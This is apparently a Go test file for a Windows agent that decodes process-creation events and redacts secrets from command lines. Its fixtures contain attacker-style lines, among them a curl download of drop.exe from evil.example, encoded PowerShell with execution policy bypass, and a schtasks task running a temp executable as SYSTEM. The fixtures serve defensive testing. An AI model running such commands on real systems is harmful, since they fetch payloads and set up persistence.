package collectors

import (
	"context"
	"crypto/sha256"
	"encoding/hex"
	"fmt"
	"os"
	"path/filepath"
	"strings"
	"testing"

	"zenplus-agent/internal/config"
)

// Security 4688 as Windows Server 2016+ renders it (Microsoft's documented
// field set), with a command line that holds a secret.
const xml4688 = `<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event"><System>
<Provider Name="Microsoft-Windows-Security-Auditing" Guid="{54849625-5478-4994-A5BA-3E3B0328C30D}"/>
<EventID>4688</EventID><Version>2</Version><Level>0</Level><Task>13312</Task>
<TimeCreated SystemTime="2026-12-12T10:00:00.1234567Z"/><EventRecordID>9001</EventRecordID>
<Channel>Security</Channel><Computer>WEB01.corp.example</Computer></System><EventData>
<Data Name="SubjectUserSid">S-1-5-18</Data><Data Name="SubjectUserName">WEB01$</Data>
<Data Name="SubjectDomainName">CORP</Data><Data Name="SubjectLogonId">0x3e7</Data>
<Data Name="NewProcessId">0x1a2c</Data><Data Name="NewProcessName">C:\Windows\System32\cmd.exe</Data>
<Data Name="TokenElevationType">%%1937</Data><Data Name="ProcessId">0x4b0</Data>
<Data Name="CommandLine">cmd.exe /c "C:\inetpub\wwwroot\x.bat" --password=Hunter2 4711 https://u:p@evil.example/a?t=1</Data>
<Data Name="TargetUserSid">S-1-5-21-1-2-3-1105</Data><Data Name="TargetUserName">svc-web</Data>
<Data Name="TargetDomainName">CORP</Data><Data Name="TargetLogonId">0x8f21c</Data>
<Data Name="ParentProcessName">C:\Windows\System32\inetsrv\w3wp.exe</Data>
<Data Name="MandatoryLabel">S-1-16-12288</Data></EventData></Event>`

const xml4689 = `<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event"><System>
<Provider Name="Microsoft-Windows-Security-Auditing"/><EventID>4689</EventID><Level>0</Level>
<TimeCreated SystemTime="2026-12-12T10:00:00.4000000Z"/><EventRecordID>9002</EventRecordID>
<Channel>Security</Channel></System><EventData>
<Data Name="SubjectUserSid">S-1-5-21-1-2-3-1105</Data><Data Name="SubjectUserName">svc-web</Data>
<Data Name="SubjectDomainName">CORP</Data><Data Name="SubjectLogonId">0x8f21c</Data>
<Data Name="Status">0x0</Data><Data Name="ProcessId">0x1a2c</Data>
<Data Name="ProcessName">C:\Windows\System32\cmd.exe</Data></EventData></Event>`

// Synthetic Sysmon event 1 (no Sysmon on the lab VMs): the documented field
// names of Sysmon's ProcessCreate schema.
const xmlSysmon1 = `<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event"><System>
<Provider Name="Microsoft-Windows-Sysmon" Guid="{5770385F-C22A-43E0-BF4C-06F5698FFBD9}"/>
<EventID>1</EventID><Version>5</Version><Level>4</Level>
<TimeCreated SystemTime="2026-12-12T10:00:01.0000000Z"/><EventRecordID>77</EventRecordID>
<Channel>Microsoft-Windows-Sysmon/Operational</Channel><Computer>WEB01</Computer></System><EventData>
<Data Name="RuleName">-</Data><Data Name="UtcTime">2026-12-12 10:00:01.000</Data>
<Data Name="ProcessGuid">{6a1b2c3d-0000-0000-0000-000000000001}</Data><Data Name="ProcessId">6700</Data>
<Data Name="Image">C:\Users\Public\tool.exe</Data><Data Name="FileVersion">-</Data>
<Data Name="CommandLine">tool.exe -pS3cret -token abc123 C:\data\in.txt</Data>
<Data Name="CurrentDirectory">C:\Users\Public\</Data><Data Name="User">CORP\alice</Data>
<Data Name="LogonGuid">{6a1b2c3d-0000-0000-0000-0000000000aa}</Data><Data Name="LogonId">0x55aa</Data>
<Data Name="TerminalSessionId">1</Data><Data Name="IntegrityLevel">Medium</Data>
<Data Name="Hashes">SHA1=0000000000000000000000000000000000000000,MD5=00000000000000000000000000000000,SHA256=ABCDEF0123456789ABCDEF0123456789ABCDEF0123456789ABCDEF0123456789,IMPHASH=00</Data>
<Data Name="ParentProcessGuid">{6a1b2c3d-0000-0000-0000-000000000000}</Data><Data Name="ParentProcessId">4000</Data>
<Data Name="ParentImage">C:\Windows\explorer.exe</Data><Data Name="ParentCommandLine">C:\Windows\Explorer.EXE /secret</Data>
<Data Name="ParentUser">CORP\alice</Data></EventData></Event>`

const xmlSysmon5 = `<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event"><System>
<Provider Name="Microsoft-Windows-Sysmon"/><EventID>5</EventID><Level>4</Level>
<TimeCreated SystemTime="2026-12-12T10:00:02.0000000Z"/><EventRecordID>78</EventRecordID>
<Channel>Microsoft-Windows-Sysmon/Operational</Channel></System><EventData>
<Data Name="UtcTime">2026-12-12 10:00:02.000</Data><Data Name="ProcessGuid">{6a1b2c3d-0000-0000-0000-000000000001}</Data>
<Data Name="ProcessId">6700</Data><Data Name="Image">C:\Users\Public\tool.exe</Data><Data Name="User">CORP\alice</Data>
</EventData></Event>`

func noSecrets(t *testing.T, s string) {
	t.Helper()
	for _, secret := range []string{"Hunter2", "S3cret", "abc123", "4711", "u:p@", "t=1", "/secret", "x.bat"} {
		if strings.Contains(s, secret) {
			t.Fatalf("secret %q survived: %q", secret, s)
		}
	}
}

func TestDecode4688ShapeByDefault(t *testing.T) {
	rec, err := decodeExecEvent(xml4688, execModeShape)
	if err != nil {
		t.Fatal(err)
	}
	want := map[string]any{"source": "security_4688", "action": "start", "pid": uint64(0x1a2c), "parent_pid": uint64(0x4b0),
		"image": `C:\Windows\System32\cmd.exe`, "parent_image": `C:\Windows\System32\inetsrv\w3wp.exe`,
		"user": `CORP\svc-web`, "user_sid": "S-1-5-21-1-2-3-1105", "logon_id": "0x8f21c", "elevation": "full",
		"integrity": "high", "command_line_mode": "shape", "record_id": uint64(9001), "event_id": 4688}
	for k, v := range want {
		if fmt.Sprint(rec[k]) != fmt.Sprint(v) {
			t.Errorf("%s = %v, want %v", k, rec[k], v)
		}
	}
	cl := rec["command_line"].(string)
	noSecrets(t, cl)
	if cl != "cmd.exe [OPTION] [ARG] --password=[REDACTED] [ARG] [ARG]" {
		t.Fatalf("shape = %q", cl)
	}
	sum := sha256.Sum256([]byte("security\x009001\x002026-12-12T10:00:00.1234567Z"))
	if rec["event_uid"] != hex.EncodeToString(sum[:]) {
		t.Fatal("event_uid differs from the detail scheme")
	}
}

func TestDecode4688MaskedKeepsPathsNeverSecrets(t *testing.T) {
	rec, err := decodeExecEvent(xml4688, execModeMasked)
	if err != nil {
		t.Fatal(err)
	}
	cl := rec["command_line"].(string)
	noSecrets(t, strings.ReplaceAll(cl, `C:\inetpub\wwwroot\x.bat`, "PATH"))
	if cl != `cmd.exe /c C:\inetpub\wwwroot\x.bat --password=[REDACTED] [VALUE] [VALUE]` || rec["command_line_mode"] != "masked" {
		t.Fatalf("masked = %q", cl)
	}
}

func TestDecodeExitsAndSysmon(t *testing.T) {
	exit, err := decodeExecEvent(xml4689, execModeShape)
	if err != nil || exit["action"] != "exit" || exit["pid"] != uint64(0x1a2c) || exit["exit_status"] != "0x0" || exit["command_line"] != nil {
		t.Fatalf("4689 = %v %v", exit, err)
	}
	start, err := decodeExecEvent(xmlSysmon1, execModeMasked)
	if err != nil {
		t.Fatal(err)
	}
	if start["source"] != "sysmon_1" || start["pid"] != uint64(6700) || start["parent_pid"] != uint64(4000) ||
		start["user"] != `CORP\alice` || start["integrity"] != "medium" || start["hash_source"] != "sysmon" ||
		start["sha256"] != strings.ToLower("ABCDEF0123456789ABCDEF0123456789ABCDEF0123456789ABCDEF0123456789") {
		t.Fatalf("sysmon 1 = %v", start)
	}
	cl := start["command_line"].(string)
	noSecrets(t, strings.ReplaceAll(cl, `C:\data\in.txt`, "PATH"))
	if cl != `tool.exe [OPTION] -token [REDACTED] C:\data\in.txt` {
		t.Fatalf("sysmon masked = %q", cl)
	}
	for k := range start {
		if strings.Contains(k, "parent_command") || strings.Contains(k, "directory") {
			t.Fatalf("field %s must not be sent", k)
		}
	}
	end, err := decodeExecEvent(xmlSysmon5, execModeShape)
	if err != nil || end["action"] != "exit" || end["process_guid"] == "" {
		t.Fatalf("sysmon 5 = %v %v", end, err)
	}
	if _, err := decodeExecEvent(strings.Replace(xml4689, "<EventID>4689", "<EventID>4624", 1), execModeShape); err == nil {
		t.Fatal("a non-execution event must be refused")
	}
}

func TestMissingCommandLineIsAbsentNotEmptyShape(t *testing.T) {
	raw := strings.Replace(xml4688, `<Data Name="CommandLine">`, `<Data Name="CommandLineX">`, 1)
	rec, err := decodeExecEvent(raw, execModeMasked)
	if err != nil || rec["command_line_mode"] != "absent" || rec["command_line"] != "" {
		t.Fatalf("rec = %v %v", rec, err)
	}
}

func TestMaskedCommandLines(t *testing.T) {
	cases := []struct{ in, want string }{
		{`powershell.exe -NoProfile -ExecutionPolicy Bypass -EncodedCommand SQBFAFgA`, `powershell.exe -NoProfile -ExecutionPolicy Bypass -EncodedCommand [REDACTED]`},
		{`powershell -enc SQBFAFgA`, `powershell.exe -enc [REDACTED]`},
		{`mysql.exe -uroot -pS3cret db`, `mysql.exe [OPTION] [OPTION] [VALUE]`},
		{`schtasks /create /tn Updater /tr "C:\Temp\u.exe" /ru SYSTEM /rp S3cret`, `schtasks.exe /create /tn [VALUE] /tr C:\Temp\u.exe /ru SYSTEM /rp [REDACTED]`},
		{`app.exe API_TOKEN=abc123 MODE=fast`, `app.exe API_TOKEN=[REDACTED] [VALUE]`},
		{`app.exe --db "Server=x;Password=Hunter2"`, `app.exe [OPTION] [VALUE]`},
		{`app.exe --config=C:\app\app.json --client-secret=abc123`, `app.exe --config=C:\app\app.json --client-secret=[REDACTED]`},
		{`curl.exe https://evil.example/drop.exe https://u:p@evil.example/x`, `curl.exe https://evil.example/drop.exe [VALUE]`},
		{`app.exe 4711 123456`, `app.exe [VALUE] [VALUE]`},
		{`app.exe "unterminated`, `app.exe [UNPARSEABLE]`},
		{"app.exe a\x01b", `app.exe [UNPARSEABLE]`},
		{"app.exe \xff", `app.exe [UNPARSEABLE]`},
		{`app.exe ` + strings.Repeat("A", execMaxCommandLineInput), `app.exe [UNPARSEABLE]`},
	}
	for _, c := range cases {
		image := `C:\x\` + strings.Fields(c.want)[0]
		if got := safeExecCommandLine(image, c.in, execModeMasked); got != c.want {
			t.Errorf("masked(%q) = %q, want %q", c.in, got, c.want)
		}
		got := safeExecCommandLine(image, c.in, execModeShape)
		for _, secret := range []string{"S3cret", "abc123", "Hunter2", "4711", "SQBFAFgA", "u:p@", "Updater"} {
			if strings.Contains(got, secret) {
				t.Errorf("shape(%q) leaked %q: %q", c.in, secret, got)
			}
		}
	}
}

func TestSplitWindowsCommandLine(t *testing.T) {
	cases := map[string][]string{
		`a b  c`:                      {"a", "b", "c"},
		`"a b" c`:                     {"a b", "c"},
		`a\\\"b`:                      {`a\"b`},
		`a\\\\"b c"`:                  {`a\\b c`},
		`C:\dir\ "x y"`:               {`C:\dir\`, "x y"},
		`a ""`:                        {"a", ""},
		"\ta\t":                       {"a"},
		`a\b`:                         {`a\b`},
		`"C:\Program Files\x.exe" -q`: {`C:\Program Files\x.exe`, "-q"},
	}
	for in, want := range cases {
		got, ok := splitWindowsCommandLine(in)
		if !ok || strings.Join(got, "|") != strings.Join(want, "|") {
			t.Errorf("split(%q) = %q %v, want %q", in, got, ok, want)
		}
	}
}

func TestExecQueriesHaveOwnKeysAndSources(t *testing.T) {
	q := execQueries(config.ProcessExecConfig{Enabled: true})
	if len(q) != 2 || q[0].Channel != "Security" || q[1].Channel != sysmonChannel || !q[0].NoMessage {
		t.Fatalf("queries = %+v", q)
	}
	if q[0].XPath != "*[System[(EventID=4688)]]" || !isExecKey(q[0].Key) || q[0].Key == q[1].Key {
		t.Fatalf("query = %+v", q[0])
	}
	withExits := execQueries(config.ProcessExecConfig{Enabled: true, Sources: []string{"security_4688"}, Exits: true})
	if len(withExits) != 1 || withExits[0].XPath != "*[System[(EventID=4688 or EventID=4689)]]" || withExits[0].Key == q[0].Key {
		t.Fatalf("exits = %+v", withExits)
	}
	if len(execQueries(config.ProcessExecConfig{Enabled: true, Sources: []string{"bogus"}})) != 0 {
		t.Fatal("unknown sources must be ignored")
	}
}

func TestReconcileExecCursors(t *testing.T) {
	cursors := map[string]string{"abc": "evt", "exec:1": "p1"}
	r := Result{}
	reconcileExecCursors(true, cursors, &r)
	if r.EventCursors != nil {
		t.Fatal("nothing ran: cursors must be left as they are")
	}
	r = Result{EventCursors: map[string]string{"abc": "evt2"}} // the event collector kept its own keys only
	reconcileExecCursors(true, cursors, &r)
	if r.EventCursors["exec:1"] != "p1" || r.EventCursors["abc"] != "evt2" {
		t.Fatalf("on: %v", r.EventCursors)
	}
	r = Result{}
	reconcileExecCursors(false, cursors, &r)
	if _, ok := r.EventCursors["exec:1"]; ok || r.EventCursors["abc"] != "evt" {
		t.Fatalf("off: %v", r.EventCursors)
	}
}

func TestCollectProcessExecBudgetsHashesAndSysmonAbsence(t *testing.T) {
	dir := t.TempDir()
	image := filepath.Join(dir, "cmd.exe")
	if err := os.WriteFile(image, []byte("binary"), 0o600); err != nil {
		t.Fatal(err)
	}
	raw := strings.ReplaceAll(xml4688, `C:\Windows\System32\cmd.exe`, image)
	original := readDetailedEvents
	defer func() { readDetailedEvents = original }()
	readDetailedEvents = func(_ context.Context, q detailQuery, cursor string, limit, _ int) (detailRead, error) {
		if q.Channel == sysmonChannel {
			return detailRead{}, channelNotFound(q.Channel)
		}
		if cursor != "" {
			t.Fatalf("cursor %q", cursor)
		}
		events := []detailEvent{
			{Raw: raw, Bookmark: "b1"},
			{Raw: raw, Bookmark: "b2"}, // the same event again: counted once
			{Raw: "<not xml", Bookmark: "b3"},
		}
		return detailRead{Events: events}, nil
	}
	r := Result{Inventory: map[string]any{}, Errors: map[string]string{}}
	cfg := config.ProcessExecConfig{Enabled: true, Hash: true}
	collectProcessExec(context.Background(), cfg, map[string]string{"evt": "kept"}, &r)
	if len(r.Metrics) != 1 || r.Metrics[0].Kind != "process_exec" {
		t.Fatalf("metrics = %v", r.Metrics)
	}
	d := r.Metrics[0].Data
	want := sha256.Sum256([]byte("binary"))
	if d["sha256"] != hex.EncodeToString(want[:]) || d["hash_status"] != "ok" || d["hash_source"] != "agent" {
		t.Fatalf("hash = %v", d)
	}
	if len(r.Errors) != 0 {
		t.Fatalf("Sysmon absence is not an error: %v", r.Errors)
	}
	keys := execQueries(cfg)
	if r.EventCursors[keys[0].Key] != "b3" || r.EventCursors["evt"] != "kept" {
		t.Fatalf("cursors = %v", r.EventCursors)
	}
	status := r.Inventory["process_execution"].(map[string]any)["sources"].([]map[string]any)
	if status[0]["undecodable"] != 1 || status[1]["state"] != "absent" {
		t.Fatalf("status = %v", status)
	}
	// A gone image is "unavailable", never blank; no hashing when off.
	budget := int64(execHashBudget)
	if sum, st := execHashImage(filepath.Join(dir, "gone.exe"), &budget); sum != "" || st != "unavailable" {
		t.Fatalf("gone = %q %q", sum, st)
	}
	budget = 1
	if _, st := execHashImage(filepath.Join(dir, "cmd.exe"), &budget); st != "ok" {
		t.Fatalf("a cached hash needs no budget: %q", st)
	}
	other := filepath.Join(dir, "other.exe")
	_ = os.WriteFile(other, []byte("more bytes"), 0o600)
	if _, st := execHashImage(other, &budget); st != "budget" {
		t.Fatalf("over budget = %q", st)
	}
	r = Result{Inventory: map[string]any{}, Errors: map[string]string{}}
	collectProcessExec(context.Background(), config.ProcessExecConfig{Enabled: true, Sources: []string{"security_4688"}}, nil, &r)
	if r.Metrics[0].Data["hash_status"] != "disabled" {
		t.Fatalf("hash off = %v", r.Metrics[0].Data)
	}
}

func TestSecurityChannelErrorIsACollectionError(t *testing.T) {
	original := readDetailedEvents
	defer func() { readDetailedEvents = original }()
	readDetailedEvents = func(_ context.Context, q detailQuery, _ string, _, _ int) (detailRead, error) {
		return detailRead{}, fmt.Errorf("access denied")
	}
	r := Result{Inventory: map[string]any{}, Errors: map[string]string{}}
	collectProcessExec(context.Background(), config.ProcessExecConfig{Enabled: true, Sources: []string{"security_4688"}}, nil, &r)
	if r.Errors["process_exec:security_4688"] == "" {
		t.Fatalf("errors = %v", r.Errors)
	}
}
